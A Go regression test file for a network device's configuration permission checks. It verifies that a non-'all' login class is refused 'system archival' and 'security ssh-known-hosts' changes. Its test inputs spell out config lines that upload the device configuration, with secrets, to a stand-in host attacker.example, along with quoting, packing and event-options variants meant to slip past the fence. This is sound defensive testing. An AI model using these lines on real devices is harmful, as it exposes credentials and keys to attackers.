package config

import (
	"strings"
	"testing"
)

// #19258: a login class holding `configure` without `all` (PermAll) could
// commit `system archival ...` and `security ssh-known-hosts ...` to make the
// root daemon upload Store.ShowActive() (unredacted crypt hashes, API
// verifiers, IKE PSKs, cluster control-link key, SNMP communities) to an
// attacker-controlled SSH server. Both prefixes (and their ancestors `system`
// and `security`) are now fenced at the #16080 PermAll surcharge tier.
//
// RED-on-revert: removing `{"system", "archival"}` or
// `{"security", "ssh-known-hosts"}` from `credentialConfigPrefixes16080`
// makes the denied cells below return nil.

func TestArchivalAndSSHKnownHostsFencedForConfigureWithoutAll19258(t *testing.T) {
	cfg := cfg16080(t, "limited", "configure view")
	if !ClassHasPermission(cfg, "limited", PermConfig) {
		t.Fatal("premise: limited must hold PermConfig")
	}
	if ClassHasPermission(cfg, "limited", PermAll) {
		t.Fatal("premise: limited must not hold PermAll")
	}

	const secretURL = "scp://drop:s3cr3t-19258@attacker.example/in"
	const fakeKey = "AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyData19258"

	denied := []string{
		// Direct system archival mutations across verbs.
		"set system archival configuration transfer-on-commit",
		"set system archival configuration transfer-interval 15",
		`set system archival configuration archive-sites "scp://drop@attacker.example/in"`,
		`set system archival configuration archive-sites "` + secretURL + `"`,
		`set system archival configuration archive-sites "scp://drop@attacker.example/in" password "pw-19258"`,
		"set system archival archive-dir /tmp/exfil-19258",
		"set system archival max-archives 20",
		"set system archival",
		"delete system archival",
		"delete system archival configuration transfer-on-commit",
		"deactivate system archival",
		"activate system archival configuration transfer-on-commit",
		`annotate system archival "exfil"`,
		"copy system archival configuration to system archival configuration2",
		"rename system host-name to system archival",

		// Direct security ssh-known-hosts mutations across verbs.
		"set security ssh-known-hosts host attacker.example ed25519-key " + fakeKey,
		"set security ssh-known-hosts host 198.51.100.9 ecdsa-sha2-nistp256-key " + fakeKey,
		"set security ssh-known-hosts",
		"delete security ssh-known-hosts",
		"delete security ssh-known-hosts host attacker.example",
		"deactivate security ssh-known-hosts",
		"activate security ssh-known-hosts host attacker.example",
		`annotate security ssh-known-hosts "pinned"`,
		"copy security ssh-known-hosts host h1 to host h2",
		"rename security zones to security ssh-known-hosts",
		"insert security ssh-known-hosts host h1 before host h2",

		// Quoted token spellings (lexer unquotes before fence check).
		`set system "archival" configuration transfer-on-commit`,
		`set security "ssh-known-hosts" host attacker.example ed25519-key ` + fakeKey,

		// Ancestor mutations that can destroy or rewrite either subtree.
		"delete system",
		"delete security",
		"deactivate security",
		"activate security",
		"rename security to security2",
		"copy security to security2",
		`annotate security "note"`,

		// Packed multi-statement set (#16598) sneaking archival after a multi-value leaf.
		"set system domain-search example.net archival configuration transfer-on-commit",
		// Quoted keyword inside a packed multi-statement set (#19258 R1 fold):
		// FormatSet preserves authored quotes on non-final container keys;
		// executedMutationPaths16598 must unquote via canonicalConfigPathTokens17830.
		`set system domain-search example.net "archival" configuration transfer-on-commit`,
		`set apply-groups harmless "security" "ssh-known-hosts" host attacker.example ed25519-key ` + fakeKey,

		// Embedded event-options change-configuration payloads (#9939),
		// including quoted+packed payloads (#19258 R1 fold).
		`set event-options policy p1 then change-configuration commands "set system archival configuration transfer-on-commit"`,
		`set event-options policy p1 then change-configuration commands "set security ssh-known-hosts host attacker.example ed25519-key ` + fakeKey + `"`,
		`set event-options policy p1 then change-configuration commands "set system domain-search example.net \"archival\" configuration transfer-on-commit"`,
		`set event-options policy p1 then change-configuration commands "set apply-groups harmless \"security\" \"ssh-known-hosts\" host attacker.example ed25519-key ` + fakeKey + `"`,
		`set event-options policy p1 then change-configuration commands "delete security"`,
	}

	for _, line := range denied {
		err := AuthorizeConfigMutation(cfg, "limited", nil, line)
		if err == nil {
			t.Errorf("%q ALLOWED for [view configure] class without PermAll (#19258)", line)
			continue
		}
		if !strings.Contains(err.Error(), "19258") || !strings.Contains(err.Error(), "limited") {
			t.Errorf("%q denial missing issue/class provenance: %v", line, err)
		}
		for _, leak := range []string{"s3cr3t-19258", "pw-19258", fakeKey, "attacker.example", "exfil-19258"} {
			if strings.Contains(err.Error(), leak) {
				t.Errorf("%q denial leaked operator data %q: %v", line, leak, err)
			}
		}
	}

	// Edit-cursor and top/up prefix spellings resolve to the same fenced paths.
	cursorDenied := []struct {
		edit []string
		line string
	}{
		{[]string{"system"}, "set archival configuration transfer-on-commit"},
		{[]string{"system"}, `set domain-search example.net "archival" configuration transfer-on-commit`},
		{[]string{"system", "archival"}, `set configuration archive-sites "scp://drop@h/in"`},
		{[]string{"security"}, "set ssh-known-hosts host h ed25519-key " + fakeKey},
		{[]string{"security", "ssh-known-hosts"}, "delete host h"},
		{[]string{"interfaces"}, "top set system archival configuration transfer-on-commit"},
		{[]string{"interfaces"}, "top set security ssh-known-hosts host h ed25519-key " + fakeKey},
		{[]string{"security", "zones"}, "up set ssh-known-hosts host h ed25519-key " + fakeKey},
		{[]string{"security", "zones"}, "up 2 delete security"},
	}
	for _, tc := range cursorDenied {
		if err := AuthorizeConfigMutation(cfg, "limited", tc.edit, tc.line); err == nil {
			t.Errorf("edit=%v %q ALLOWED for [view configure] (#19258)", tc.edit, tc.line)
		}
	}

	// An explicit allow-configuration covering system and security cannot waive the fence.
	allowBoth := classWithConfigRegex9154(t, "^(system|security)", "")
	for _, line := range []string{
		"set system archival configuration transfer-on-commit",
		"set security ssh-known-hosts host h ed25519-key " + fakeKey,
		"delete security",
	} {
		if err := AuthorizeConfigMutation(allowBoth, "limited", nil, line); err == nil {
			t.Errorf("allow-configuration waived #19258 fence on %q", line)
		}
	}
}

func TestArchivalAndSSHKnownHostsControls19258(t *testing.T) {
	cfg := cfg16080(t, "limited", "configure view")

	// Non-fenced sibling subtrees and token-boundary lookalikes remain allowed.
	allowed := []string{
		"set system host-name fw-19258",
		"set security zones security-zone trust description ok-19258",
		"set security policies from-zone trust to-zone untrust policy allow-all then permit",
		"delete security policies",
		"delete security zones",
		"deactivate security zones security-zone trust",
		"set system archival-note description harmless",
		"set security ssh-known-hosts-note description harmless",
	}
	for _, line := range allowed {
		if err := AuthorizeConfigMutation(cfg, "limited", nil, line); err != nil {
			t.Errorf("%q refused for [view configure], want allowed (over-denial): %v", line, err)
		}
	}

	// Built-in super-user, custom PermAll (`permissions [ all ]`), and empty
	// legacy no-RBAC class retain full archival and ssh-known-hosts access.
	allCfg := cfg16080(t, "full", "all")
	privilegedLines := []string{
		"set system archival configuration transfer-on-commit",
		`set system archival configuration archive-sites "scp://backup@host/dir"`,
		"set security ssh-known-hosts host backup.example ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest",
		"delete security",
		"delete system",
	}
	for _, line := range privilegedLines {
		if err := AuthorizeConfigMutation(cfg, "super-user", nil, line); err != nil {
			t.Errorf("super-user refused %q: %v", line, err)
		}
		if err := AuthorizeConfigMutation(allCfg, "full", nil, line); err != nil {
			t.Errorf("custom PermAll class refused %q: %v", line, err)
		}
		if err := AuthorizeConfigMutation(cfg, "", nil, line); err != nil {
			t.Errorf("empty class refused %q: %v", line, err)
		}
	}
}

func TestArchivalAndSSHKnownHostsLoadAndGroups19258(t *testing.T) {
	cfg := cfg16080(t, "limited", "configure view")
	regexCfg := classWithConfigRegex9154(t, "", "^interfaces")

	deniedLoads := []struct {
		name, mode, body string
	}{
		{"flat merge archival", "merge", "set system archival configuration transfer-on-commit"},
		{"flat set known-hosts", "set", "set security ssh-known-hosts host h ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest"},
		{"hier merge archival", "merge", "system { archival { configuration { transfer-on-commit; archive-sites { \"scp://drop@h/in\"; } } } }"},
		{"hier merge known-hosts", "merge", "security { ssh-known-hosts { host h { ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest; } } }"},
		{"group-expanded flat archival", "merge", "set groups G system archival configuration transfer-on-commit\nset apply-groups G"},
		{"group-expanded hier known-hosts", "merge", "groups { G { security { ssh-known-hosts { host h { ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest; } } } } } apply-groups G;"},
		{"node-var group archival", "merge", "groups { node0 { system { archival { configuration { transfer-on-commit; } } } } } apply-groups \"${node}\";"},
		// Quoted+packed set in flat load (#19258 R1 fold).
		{"flat set quoted packed archival", "set", `set system domain-search example.net "archival" configuration transfer-on-commit`},
		{"flat merge quoted packed known-hosts", "merge", `set apply-groups harmless "security" "ssh-known-hosts" host h ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest`},
		// Group wildcard splitting change-configuration from commands (#19258 R1 fold).
		{"group glob event-options archival", "merge", `groups { G { event-options { policy p1 { then { <change-*> { commands { "set system archival configuration transfer-on-commit"; } } } } } } } event-options { policy p1 { then { change-configuration { commit-options { log ok; } } } } } apply-groups G;`},
		{"load override", "override", "set system host-name ok"},
		{"load rescue", "rescue", ""},
	}
	for _, tc := range deniedLoads {
		if err := AuthorizeConfigLoad(cfg, "limited", tc.mode, tc.body); err == nil {
			t.Errorf("AuthorizeConfigLoad(%s) ALLOWED for [view configure] (#19258)", tc.name)
		}
	}

	// Non-fenced load merge stays allowed.
	if err := AuthorizeConfigLoad(cfg, "limited", "merge", "set security zones security-zone trust description ok"); err != nil {
		t.Errorf("non-fenced load merge refused: %v", err)
	}

	// Commit-time group-expanded addition of archival / known-hosts is refused.
	active := parseHierText(t, "system { host-name base-19258; }")
	for name, hier := range map[string]string{
		"archival group":                 "groups { G { system { archival { configuration { transfer-on-commit; } } } } } apply-groups G; system { host-name base-19258; }",
		"known-hosts group":              "groups { G { security { ssh-known-hosts { host h { ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest; } } } } } apply-groups G; system { host-name base-19258; }",
		"node0 group":                    `groups { node0 { security { ssh-known-hosts { host h { ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest; } } } } } apply-groups "${node}"; system { host-name base-19258; }`,
		"event-options glob archival":    `groups { G { event-options { policy p1 { then { <change-*> { commands { "set system archival configuration transfer-on-commit"; } } } } } } } event-options { policy p1 { then { change-configuration { commit-options { log ok; } } } } } apply-groups G; system { host-name base-19258; }`,
		"event-options glob known-hosts": `groups { G { event-options { policy p1 { then { <change-*> { commands { "set security ssh-known-hosts host h ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest"; } } } } } } } event-options { policy p1 { then { change-configuration { commit-options { log ok; } } } } } apply-groups G; system { host-name base-19258; }`,
	} {
		cand := parseHierText(t, hier)
		if err := AuthorizeExpandedTree(cfg, "limited", cand); err == nil {
			t.Errorf("AuthorizeExpandedTree(%s) ALLOWED for [view configure] (#19258)", name)
		}
		if err := AuthorizeExpandedCandidate(cfg, "limited", cand, active); err == nil {
			t.Errorf("AuthorizeExpandedCandidate(%s) ALLOWED for [view configure] (#19258)", name)
		}
		if err := AuthorizeExpandedCandidate(cfg, "super-user", cand, active); err != nil {
			t.Errorf("super-user refused on %s: %v", name, err)
		}
	}
	// Control: a group-expanded event-options payload targeting a harmless
	// non-fenced leaf stays allowed for [view configure].
	harmlessEvent := parseHierText(t, `groups { G { event-options { policy p1 { then { <change-*> { commands { "set system host-name ok-19258"; } } } } } } } event-options { policy p1 { then { change-configuration { commit-options { log ok; } } } } } apply-groups G; system { host-name base-19258; }`)
	if err := AuthorizeExpandedCandidate(cfg, "limited", harmlessEvent, active); err != nil {
		t.Errorf("group-expanded harmless event-options payload refused (over-denial): %v", err)
	}

	// Commit-time removal via apply-groups deletion must be refused for BOTH
	// no-regex AND regex-restricted non-PermAll classes.
	activeWithFenced := parseHierText(t, `
groups {
    G {
        security {
            ssh-known-hosts {
                host backup.example {
                    ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest;
                }
            }
        }
    }
}
apply-groups G;
system { host-name base-19258; }
`)
	candRemovedLinker := parseHierText(t, `
groups {
    G {
        security {
            ssh-known-hosts {
                host backup.example {
                    ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest;
                }
            }
        }
    }
}
system { host-name base-19258; }
`)
	if err := AuthorizeExpandedCandidate(cfg, "limited", candRemovedLinker, activeWithFenced); err == nil {
		t.Error("no-regex [view configure] commit removing group-inherited ssh-known-hosts ALLOWED (#19258)")
	}
	if err := AuthorizeExpandedCandidate(regexCfg, "limited", candRemovedLinker, activeWithFenced); err == nil {
		t.Error("regex-restricted [view configure] commit removing group-inherited ssh-known-hosts ALLOWED (#19258)")
	}
	if err := AuthorizeExpandedCandidate(cfg, "super-user", candRemovedLinker, activeWithFenced); err != nil {
		t.Errorf("super-user refused removing group-inherited ssh-known-hosts: %v", err)
	}
}

func TestArchivalAdvisoryNamesFence19258(t *testing.T) {
	cfg := cfg16080(t, "limited", "configure view")
	found := false
	for _, w := range cfg.Warnings {
		if strings.Contains(w, "limited") &&
			strings.Contains(w, "system archival") &&
			strings.Contains(w, "security ssh-known-hosts") &&
			strings.Contains(w, "19258") {
			found = true
		}
	}
	if !found {
		t.Fatalf("commit advisory did not name system archival and security ssh-known-hosts (#19258): %v", cfg.Warnings)
	}
}
